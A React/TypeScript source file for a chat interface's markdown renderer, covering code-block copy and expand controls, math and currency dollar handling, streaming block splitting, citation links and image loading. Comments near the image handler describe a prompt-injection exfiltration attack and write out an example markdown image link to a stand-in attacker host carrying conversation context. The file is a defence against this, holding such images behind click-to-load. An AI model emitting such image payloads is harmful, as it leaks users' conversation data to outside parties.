import {
  Children,
  isValidElement,
  memo,
  useCallback,
  useEffect,
  useRef,
  useState,
  type ComponentPropsWithoutRef,
  type ReactElement,
  type ReactNode,
} from 'react'
import ReactMarkdown, { defaultUrlTransform, type Options } from 'react-markdown'
import remarkBreaks from 'remark-breaks'
import remarkGfm from 'remark-gfm'
import remarkMath from 'remark-math'
import rehypeHighlight from 'rehype-highlight'
import rehypeKatex from 'rehype-katex'
import { Check, Copy, ImageIcon, WrapText, X } from 'lucide-react'
import 'katex/dist/katex.min.css'
import { cn } from '@/lib/utils'
import {
  Drawer,
  DrawerClose,
  DrawerContent,
  DrawerDescription,
  DrawerTitle,
} from '@/components/ui/drawer'
import { Button } from '@/components/ui/button'
import { isCitationLinkText, supersToAscii } from '../chat/citation-render'
import { copyCodeBlockToClipboard } from '../chat/clipboard'

// Per-control "Copied" indicator: flips true on a successful copy and
// auto-reverts after 1600ms (the design-system copied-state duration),
// clearing its timer on unmount.
function useCopied(): [boolean, () => void] {
  const [copied, setCopied] = useState(false)
  const timer = useRef<ReturnType<typeof setTimeout> | null>(null)
  const fire = useCallback(() => {
    setCopied(true)
    if (timer.current) clearTimeout(timer.current)
    timer.current = setTimeout(() => setCopied(false), 1600)
  }, [])
  useEffect(() => () => clearTimeout(timer.current ?? undefined), [])
  return [copied, fire]
}

// react-markdown renders the fence as <pre><code class="language-xxx hljs">.
// The language class is set from the fence info string regardless of whether
// rehype-highlight ran, so it's readable from the <code> child at render time
// (the trailing streaming block has the class but no `hljs`). Falls back to
// `text` when the fence carries no language.
function codeLanguage(children: ReactNode): string {
  const child = Children.toArray(children).find(isValidElement) as
    | ReactElement<{ className?: string }>
    | undefined
  return child?.props.className?.match(/language-(\S+)/)?.[1]?.toLowerCase() ?? 'text'
}

// Two-corner expand bracket (top-right + bottom-left), matching the design
// prototype's iOS-style glyph rather than Lucide's four-arrow Expand. Drawn to
// Lucide's 24-grid conventions (currentColor, round caps, stroke width 2) so it
// sits at the same visual weight as the Copy/Check chrome icons beside it.
function ExpandBracket({ className }: { className?: string }) {
  return (
    <svg
      className={className}
      viewBox="0 0 24 24"
      fill="none"
      stroke="currentColor"
      strokeWidth={2}
      strokeLinecap="round"
      strokeLinejoin="round"
      aria-hidden
    >
      <path d="M14 4h6v6" />
      <path d="M10 20H4v-6" />
    </svg>
  )
}

// Defense-in-depth against markdown-image exfiltration (the "Memory Heist"
// prompt-injection class): assistant markdown is model output, so an injected
// `![](https://attacker/?d=<context>)` would auto-fire a GET on render and leak
// conversation context. The CSP `img-src` is one backstop; this classifier is
// the renderer-side half. Same-origin / `data:` / `blob:` images are the app's
// own or generated content and render inline; any cross-origin http(s) src is
// held behind a click-to-load control so nothing leaves the page until the user
// asks for it. Unlike `sanitizeUrl` in chat/clipboard.ts (a protocol allowlist
// that blanks `data:`), the render path must keep `data:`/`blob:` and further
// split same-origin from remote http(s) — different enough to warrant its own.
type ImageSrcKind =
  | { type: 'inline' } // data:, blob:, or same-origin http(s) — render normally
  | { type: 'remote'; host: string } // cross-origin http(s) — click-to-load
  | { type: 'blocked' } // unsafe protocol (javascript:, …) or malformed

function classifyImageSrc(src: string | undefined): ImageSrcKind {
  if (!src) return { type: 'blocked' }
  // SSR / prerender guard: with no known origin we can't prove same-origin, so
  // http(s) falls through to `remote` (never auto-loads). Assistant markdown is
  // client-rendered in practice, so this branch is essentially never hit.
  const base = typeof window !== 'undefined' ? window.location.origin : undefined
  let url: URL
  try {
    url = base ? new URL(src, base) : new URL(src)
  } catch {
    return { type: 'blocked' }
  }
  if (url.protocol === 'data:' || url.protocol === 'blob:') {
    return { type: 'inline' }
  }
  if (url.protocol === 'http:' || url.protocol === 'https:') {
    if (base && url.origin === base) return { type: 'inline' }
    return { type: 'remote', host: url.host }
  }
  return { type: 'blocked' }
}

// react-markdown's defaultUrlTransform blanks any protocol outside its safe set
// (http(s)/mailto/xmpp/irc), which also strips `data:` and `blob:` image srcs
// before they reach our `img` handler. Those are the app's own / generated
// images and must survive, so preserve them for `<img src>` while delegating
// everything else (crucially, still blanking `javascript:`/`vbscript:`) to the
// default. Cross-origin http(s) passes straight through here and is gated later
// by classifyImageSrc into the click-to-load path.
function imageAwareUrlTransform(value: string, key: string, node: unknown): string {
  const tagName = (node as { tagName?: string } | null)?.tagName
  if (key === 'src' && tagName === 'img') {
    const proto = value.slice(0, value.indexOf(':')).toLowerCase()
    if (proto === 'data' || proto === 'blob') return value
  }
  return defaultUrlTransform(value)
}

// Shared <img> for both the inline case and the post-click remote case. Every
// image carries `referrerPolicy="no-referrer"` (so a loaded remote image can't
// leak the current URL as a Referer) and `loading="lazy"`.
function MarkdownImg({ src, alt }: { src: string; alt?: string }) {
  return (
    <img
      src={src}
      alt={alt ?? ''}
      loading="lazy"
      referrerPolicy="no-referrer"
      className="my-2 max-w-full rounded-md"
    />
  )
}

// Click-to-load stand-in for a cross-origin image. Inline-level markup only
// (<button>/<span>) — markdown images render inside a <p>, and a block child
// there triggers React's div-in-p hydration warning. Reveals the real <img>
// (via MarkdownImg) on explicit click; before that it fires no network request.
function RemoteImagePlaceholder({ src, alt, host }: { src: string; alt?: string; host: string }) {
  const [loaded, setLoaded] = useState(false)
  if (loaded) return <MarkdownImg src={src} alt={alt} />
  const label = alt?.trim() ? alt.trim() : 'image'
  return (
    <button
      type="button"
      onClick={() => setLoaded(true)}
      title={`Load image from ${host}`}
      aria-label={`Load image from ${host}: ${label}`}
      className="my-2 inline-flex max-w-full items-center gap-2 rounded-md border border-border bg-muted/40 px-3 py-2 text-left text-sm text-muted-foreground transition hover:bg-muted hover:text-foreground focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-ring/50"
    >
      <ImageIcon className="size-4 shrink-0" aria-hidden />
      <span className="min-w-0 truncate">
        Load image from <span className="font-medium">{host}</span>
      </span>
    </button>
  )
}

// Markdown `img` handler. Cross-origin http(s) images from model output are
// held behind a click-to-load control; same-origin / data: / blob: render
// inline; unsafe or malformed srcs fall back to their alt text as plain prose.
function MarkdownImage({ src, alt }: { src: string | undefined; alt?: string }) {
  const kind = classifyImageSrc(src)
  if (kind.type === 'blocked') {
    return alt?.trim() ? <span className="text-muted-foreground">{alt}</span> : null
  }
  if (kind.type === 'inline') return <MarkdownImg src={src!} alt={alt} />
  return <RemoteImagePlaceholder src={src!} alt={alt} host={kind.host} />
}

// Fenced code blocks render against a theme-aware surface (see the `.cb` /
// `.hljs-*` rules in styles.css): a light, etched card in light mode and the
// github-dark island in dark mode. On touch (coarse pointer) a persistent
// header bar exposes Copy + Expand without overlapping the code's first line;
// on fine pointers the legacy hover Copy button is kept unchanged. Expand
// opens the shared shadcn Drawer as a full reader with a soft-wrap toggle.
function CodeBlockPre({ children, ...props }: ComponentPropsWithoutRef<'pre'>) {
  const preRef = useRef<HTMLPreElement>(null)
  const [copied, fireCopied] = useCopied()
  const [expanded, setExpanded] = useState(false)
  const language = codeLanguage(children)

  const handleCopy = useCallback(async () => {
    const code = preRef.current?.textContent ?? ''
    const ok = await copyCodeBlockToClipboard(code, language)
    if (ok) fireCopied()
  }, [language, fireCopied])

  const copyGlyph = copied ? (
    <Check className="size-3.5" aria-hidden />
  ) : (
    <Copy className="size-3.5" aria-hidden />
  )

  return (
    <>
      <div className="cb group relative my-3 first:mt-0 last:mb-0">
        <div className="cb-head">
          <span className="cb-lang">{language}</span>
          <div className="cb-acts">
            <button
              type="button"
              onClick={() => setExpanded(true)}
              aria-label="Expand code"
              data-testid="expand-code-button"
              className="cb-btn cb-btn-icon"
            >
              <ExpandBracket className="size-[15px]" />
            </button>
            <button
              type="button"
              onClick={handleCopy}
              aria-label={copied ? 'Copied' : 'Copy code'}
              className="cb-btn cb-btn-icon"
            >
              {copyGlyph}
            </button>
          </div>
        </div>
        <pre ref={preRef} data-testid="markdown-pre" className="cb-body" {...props}>
          {children}
        </pre>
        <button
          type="button"
          onClick={handleCopy}
          aria-label={copied ? 'Copied' : 'Copy code'}
          title={copied ? 'Copied' : 'Copy code'}
          data-testid="copy-code-button"
          className="cb-legacy-copy absolute right-2 top-2 inline-flex h-7 w-7 items-center justify-center rounded-md opacity-0 transition focus-visible:opacity-100 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-ring/50 group-hover:opacity-100"
        >
          {copyGlyph}
        </button>
      </div>
      <CodeExpandDrawer
        open={expanded}
        onOpenChange={setExpanded}
        language={language}
        code={preRef.current?.textContent ?? ''}
      >
        {children}
      </CodeExpandDrawer>
    </>
  )
}

// Full-screen reader for a single code block, built on the shared shadcn
// Drawer (vaul bottom sheet) so it inherits the standard scrim, rounded
// bg-popover surface, drag handle, and Esc/scrim/drag dismissal. Renders the
// same already-highlighted `children` inside the theme-aware card; a soft-wrap
// toggle (default on) flips the body's white-space for long lines.
function CodeExpandDrawer({
  open,
  onOpenChange,
  language,
  code,
  children,
}: {
  open: boolean
  onOpenChange: (open: boolean) => void
  language: string
  code: string
  children: ReactNode
}) {
  const [wrapped, setWrapped] = useState(true)
  const [copied, fireCopied] = useCopied()
  const lineCount = code.replace(/\n+$/, '').split('\n').length

  const handleCopy = useCallback(async () => {
    const ok = await copyCodeBlockToClipboard(code, language)
    if (ok) fireCopied()
  }, [code, language, fireCopied])

  return (
    <Drawer open={open} onOpenChange={onOpenChange}>
      <DrawerContent data-testid="code-expand-drawer">
        <div className="flex shrink-0 items-start gap-2 px-2 pt-1 pb-2">
          <div className="min-w-0 flex-1">
            <DrawerTitle>{language}</DrawerTitle>
            <DrawerDescription className="font-mono text-xs">
              {lineCount} {lineCount === 1 ? 'line' : 'lines'} · read-only
            </DrawerDescription>
          </div>
          <DrawerClose asChild>
            <Button
              type="button"
              variant="ghost"
              size="icon-sm"
              aria-label="Close"
              className="shrink-0 rounded-full bg-muted hover:bg-muted dark:hover:bg-muted"
            >
              <X />
            </Button>
          </DrawerClose>
        </div>
        {/* p-2 keeps the card's 1px box-shadow ring + soft drop shadow clear
            of the scroll container's clip box on all four sides — overflow-y
            auto clips both axes, which would otherwise shave the ring edges. */}
        <div className="min-h-0 flex-1 overflow-y-auto p-2">
          <div className="cb">
            <pre className={cn('cb-body', wrapped && 'is-wrapped')}>{children}</pre>
          </div>
        </div>
        <div className="flex shrink-0 justify-end gap-2 px-2 pt-2 pb-4">
          <Button
            type="button"
            variant="outline"
            size="lg"
            aria-pressed={wrapped}
            onClick={() => setWrapped((w) => !w)}
            className={cn(wrapped && 'cb-wrap-on')}
          >
            <WrapText />
            Soft wrap
          </Button>
          <Button type="button" size="lg" onClick={handleCopy}>
            {copied ? <Check /> : <Copy />}
            {copied ? 'Copied' : 'Copy'}
          </Button>
        </div>
      </DrawerContent>
    </Drawer>
  )
}

// remark-math treats content after the opening $$ on the same line as the
// info string (like a fence's language tag). LLMs commonly emit
// $$expr\n...\n...expr$$ which silently drops the first/last line — rewrite
// multi-line $$...$$ blocks so the markers always sit on their own lines.
export function normalizeMathFences(text: string): string {
  return text.replace(/\$\$([\s\S]*?)\$\$/g, (_, inner: string) => {
    if (!inner.includes('\n')) return `$$${inner}$$`
    const body = inner.startsWith('\n') ? inner : `\n${inner}`
    const final = body.endsWith('\n') ? body : `${body}\n`
    return `$$${final}$$`
  })
}

// KaTeX expands this macro to `\$` (literal dollar) at render time. Used as a
// stand-in for `\$` inside inline math spans because micromark-extension-math
// doesn't honor `\$` as an escape and would close the span at the bare `$`.
export const KATEX_DOLLAR_MACRO = '\\zsDollar'

// Disambiguate the `$` character in chat markdown. LLMs mix three uses on the
// same line:
//  - Currency:        `$5 per 1M tokens`, `**$0.50 per share**`
//  - Inline math:     `$\rightarrow$`, `$(15{,}000/1{,}000{,}000) \times \$5$`
//  - Math with $-opener: `$3.75 / 15{,}000 \text{ words per hour} = \mathbf{\$0.25}$`
// Default remark-math closes every `$...$` regardless of intent, so unescaped
// currency pairs get rendered as italic mathmode and digit-opened math spans
// get truncated. Walk line-by-line (skipping ``` and $$ fences) and run three
// classification passes per line:
//  A. `$<non-digit-non-space-non-$>...$` — unambiguous math. Lock with a
//     placeholder so later passes don't pair its delimiters with currency.
//  B. `$<digit>...$` — math iff content contains a `\<letter>` LaTeX command;
//     otherwise a currency pair, escape both delimiters with `\`.
//  C. Remaining unmatched `$<digit>` — singleton currency, escape with `\`.
// Inside any span classified as math, `\$` is rewritten to KATEX_DOLLAR_MACRO
// before remark-math parses; rehype-katex expands it back to `\$` at render.
export function disambiguateDollarSpans(text: string): string {
  const lines = text.split('\n')
  let inFence = false
  let inMathFence = false
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i]
    if (line.trimStart().startsWith('```')) {
      inFence = !inFence
      continue
    }
    if (!inFence && line.trim() === '$$') {
      inMathFence = !inMathFence
      continue
    }
    if (inFence || inMathFence) continue
    lines[i] = processDollarLine(line)
  }
  return lines.join('\n')
}

// Span content alternation tries `\\.` first so `\$` is consumed as a 2-char
// escape rather than terminating the span mid-string. Non-greedy `*?` pairs
// each opener with its nearest valid closer. The three pass regexes are
// compiled once at module load (not per line) — processDollarLine runs on the
// trailing block on every streaming delta, so per-line recompilation here was
// the dominant mid-stream render cost. Reusing a `g`-flagged regex across
// String.replace calls is safe: replace resets lastIndex to 0 when it finishes.
const SPAN_CONTENT = String.raw`(?:\\.|[^$\\\n])*?`
// Pass A: clearly-math openers (followed by non-digit, non-space, non-`$`).
const MATH_OPENER_RE = new RegExp(String.raw`(?<![$\\])\$(?=[^\s\d$])(${SPAN_CONTENT})\$`, 'g')
// Pass B: digit-opened spans — math (has \-command) vs currency pair.
const DIGIT_OPENER_RE = new RegExp(String.raw`(?<![$\\])\$(?=\d)(${SPAN_CONTENT})\$`, 'g')
// Pass C: lone `$<digit>` with no closer on the line.
const LONE_DIGIT_RE = /(?<![$\\])\$(?=\d)/g
// Placeholder restoration. Control chars are intentional — sentinel that can't
// appear in normal prose.
// eslint-disable-next-line no-control-regex
const PLACEHOLDER_RE = /\x00MDP(\d+)PDM\x00/g

function processDollarLine(line: string): string {
  // Placeholders use a sentinel that contains no `$`, `\`, or `\n`, so later
  // passes' content regexes treat them as opaque literals.
  const placeholders: string[] = []
  const lock = (transformed: string): string => {
    const id = placeholders.length
    placeholders.push(transformed)
    return `\x00MDP${id}PDM\x00`
  }
  const intoMath = (inner: string): string =>
    `$${inner.replace(/\\\$/g, `${KATEX_DOLLAR_MACRO} `)}$`

  line = line.replace(MATH_OPENER_RE, (_, inner: string) => lock(intoMath(inner)))
  line = line.replace(DIGIT_OPENER_RE, (_, inner: string) =>
    /\\[a-zA-Z]/.test(inner) ? lock(intoMath(inner)) : `\\$${inner}\\$`,
  )
  line = line.replace(LONE_DIGIT_RE, '\\$')

  if (placeholders.length > 0) {
    line = line.replace(PLACEHOLDER_RE, (_, idx: string) => placeholders[+idx])
  }
  return line
}

// Progressive markdown: split the accumulating text on blank-line
// boundaries. Completed blocks are memoized so they don't re-render as
// the trailing (incomplete) block keeps growing. Walk line-by-line and
// track fence state so a blank line inside ``` ... ``` does not split
// the code block into fragments.
export function splitBlocks(text: string): {
  completed: string[]
  trailing: string
} {
  const lines = text.split('\n')
  const completed: string[] = []
  let current: string[] = []
  let inFence = false
  let inMathFence = false

  for (const line of lines) {
    const isBlank = line.trim() === ''

    if (isBlank && !inFence && !inMathFence) {
      if (current.length > 0) {
        completed.push(current.join('\n'))
        current = []
      }
      continue
    }

    current.push(line)
    if (line.trimStart().startsWith('```')) inFence = !inFence
    else if (!inFence && line.trim() === '$$') inMathFence = !inMathFence
  }

  const trailing = current.length > 0 ? current.join('\n') : ''
  return { completed, trailing }
}

export const BlockView = memo(function BlockView({ text }: { text: string }) {
  return <RenderedBlock text={text} highlight />
})

export function RenderedBlock({ text, highlight }: { text: string; highlight: boolean }) {
  // The trailing (incomplete) block during streaming skips rehype-highlight
  // because hljs.highlightAuto runs ~190 language grammars against the full
  // code body on every text delta — for an unclosed fence (CommonMark/GFM
  // treat that as extending to end-of-document) this is the dominant
  // mid-stream render cost. The block flows through BlockView with
  // highlight={true} the moment its block boundary closes, so completed
  // code is highlighted exactly once.
  // rehype-katex parses against explicit `$`/`$$` markers, so it has no
  // auto-detect cost analogous to hljs.highlightAuto's ~190-grammar scan —
  // safe to run on both completed and trailing blocks. An unclosed
  // mid-stream `$$` falls through as text until the closing marker arrives.
  // Dollar/math disambiguation runs per block, not over the whole document.
  // For completed blocks it's memoized by BlockView (runs once); only the
  // trailing block re-runs it per streaming delta, and that block is small.
  // disambiguateDollarSpans is line-internal and fence-aware, and splitBlocks
  // never lets a code/$$ fence cross a block boundary, so per-block output
  // matches whole-document preprocessing exactly.
  const source = disambiguateDollarSpans(text)
  const katexOptions = { macros: { [KATEX_DOLLAR_MACRO]: '\\$' } }
  const rehypePlugins: Options['rehypePlugins'] = highlight
    ? [
        [rehypeHighlight, { detect: true, ignoreMissing: true }],
        [rehypeKatex, katexOptions],
      ]
    : [[rehypeKatex, katexOptions]]
  return (
    <ReactMarkdown
      remarkPlugins={[remarkGfm, remarkBreaks, remarkMath]}
      rehypePlugins={rehypePlugins}
      urlTransform={imageAwareUrlTransform}
      components={{
        // Block-level rhythm. ReactMarkdown emits semantic HTML and
        // inherits browser defaults (minimal margins) — without these
        // overrides headings butt against paragraphs, lists collapse,
        // and <hr> renders nearly invisible. The `first:mt-0 last:mb-0`
        // pattern keeps the first/last child of a block flush with the
        // surrounding container so the message bubble's own padding
        // owns the outer rhythm.
        h1: ({ children, ...props }) => (
          <h1 className="mt-4 mb-2 text-2xl font-bold first:mt-0" {...props}>
            {children}
          </h1>
        ),
        h2: ({ children, ...props }) => (
          <h2 className="mt-4 mb-1.5 text-xl font-bold first:mt-0" {...props}>
            {children}
          </h2>
        ),
        h3: ({ children, ...props }) => (
          <h3 className="mt-3 mb-1.5 text-lg font-semibold first:mt-0" {...props}>
            {children}
          </h3>
        ),
        h4: ({ children, ...props }) => (
          <h4 className="mt-2.5 mb-1 text-base font-semibold first:mt-0" {...props}>
            {children}
          </h4>
        ),
        // 12px between paragraphs. Lists keep plain bullets 4px apart; a loose
        // list (items holding paragraphs, like a list of issues each with a
        // line of detail) spaces its items like paragraphs instead.
        p: ({ children, ...props }) => (
          <p className="my-3 leading-relaxed first:mt-0 last:mb-0" {...props}>
            {children}
          </p>
        ),
        ul: ({ children, ...props }) => (
          <ul
            className="my-3 list-disc space-y-1 pl-6 first:mt-0 last:mb-0 has-[>li>p]:space-y-3"
            {...props}
          >
            {children}
          </ul>
        ),
        ol: ({ children, ...props }) => (
          <ol
            className="my-3 list-decimal space-y-1 pl-6 first:mt-0 last:mb-0 has-[>li>p]:space-y-3"
            {...props}
          >
            {children}
          </ol>
        ),
        li: ({ children, ...props }) => (
          <li className="leading-relaxed" {...props}>
            {children}
          </li>
        ),
        hr: ({ ...props }) => <hr className="my-3 border-0 border-t border-border" {...props} />,
        blockquote: ({ children, ...props }) => (
          <blockquote
            className="my-3 border-l-2 border-border pl-4 italic text-muted-foreground"
            {...props}
          >
            {children}
          </blockquote>
        ),
        pre: CodeBlockPre,
        // Assistant markdown is model output: hold cross-origin images behind a
        // click-to-load control so a prompt-injected `![](https://attacker/…)`
        // can't auto-exfiltrate conversation context on render. See MarkdownImage.
        img: ({ src, alt }) => (
          <MarkdownImage src={typeof src === 'string' ? src : undefined} alt={alt} />
        ),
        code: ({ className, children, ...rest }) => {
          const isInline = !String(children).includes('\n')
          if (isInline) {
            return (
              <code
                className="rounded bg-muted px-1.5 py-0.5 font-mono text-[0.9em] text-foreground"
                {...rest}
              >
                {children}
              </code>
            )
          }
          return (
            <code className={className} {...rest}>
              {children}
            </code>
          )
        },
        table: ({ children }) => (
          <div className="my-3 overflow-x-auto rounded-md border border-border first:mt-0 last:mb-0">
            <table className="w-full border-collapse text-sm">{children}</table>
          </div>
        ),
        thead: ({ children, ...props }) => (
          <thead className="bg-muted/50" {...props}>
            {children}
          </thead>
        ),
        tbody: ({ children, ...props }) => (
          <tbody className="[&_tr:not(:last-child)]:border-b [&_tr]:border-border" {...props}>
            {children}
          </tbody>
        ),
        tr: ({ children, ...props }) => <tr {...props}>{children}</tr>,
        th: ({ children, style, ...props }) => (
          <th
            className="border-b border-border px-3 py-2 text-left align-top font-semibold"
            style={style}
            {...props}
          >
            {children}
          </th>
        ),
        td: ({ children, style, ...props }) => (
          <td className="px-3 py-2 align-top [&>p]:my-0" style={style} {...props}>
            {children}
          </td>
        ),
        // Inline citation markers from
        // composeAssistantText render as `[<superscript>](<URL>)`. The
        // child text is a single string of Unicode superscript digits
        // — detect that shape and render with align-super sizing so
        // the marker reads as a superscript without stacking superscript
        // glyphs inside an actual <sup>. Non-citation links keep a plain
        // styling pass (ReactMarkdown previously rendered them with no
        // overrides; this is also a small drive-by polish).
        a: ({ children, href, ...rest }) => {
          const onlyChild = Children.toArray(children)
          const text =
            onlyChild.length === 1 && typeof onlyChild[0] === 'string' ? onlyChild[0] : null
          const isCitation = text !== null && isCitationLinkText(text)
          if (isCitation) {
            // Use Unicode supers in the markdown source as a citation
            // signal, then render ASCII digits at superscript position
            // for legibility. Matches Venice's visual: raised by
            // `vertical-align: super`, ~75% body size, persistent
            // underline, small left margin so digits don't hug the
            // preceding word/punctuation.
            return (
              <a
                {...rest}
                href={href}
                data-testid="citation-link"
                target="_blank"
                rel="noopener noreferrer"
                className="ml-0.5 align-super text-[0.75em] text-muted-foreground underline underline-offset-2 decoration-from-font hover:text-foreground"
              >
                {supersToAscii(text!)}
              </a>
            )
          }
          return (
            <a
              {...rest}
              href={href}
              target="_blank"
              rel="noopener noreferrer"
              className="text-link hover:underline"
            >
              {children}
            </a>
          )
        },
      }}
    >
      {source}
    </ReactMarkdown>
  )
}

export function ProgressiveMarkdown({ text }: { text: string }) {
  // normalizeMathFences + splitBlocks stay at the document level — they're
  // cheap O(n) scans and splitBlocks needs the normalized fence lines to keep
  // multi-line $$...$$ blocks intact. The expensive per-line dollar
  // disambiguation is deferred into RenderedBlock so completed blocks (via
  // memoized BlockView) preprocess once instead of on every delta.
  const { completed, trailing } = splitBlocks(normalizeMathFences(text))
  return (
    <>
      {completed.map((block, i) => (
        <BlockView key={i} text={block} />
      ))}
      {trailing ? <RenderedBlock text={trailing} highlight={false} /> : null}
    </>
  )
}
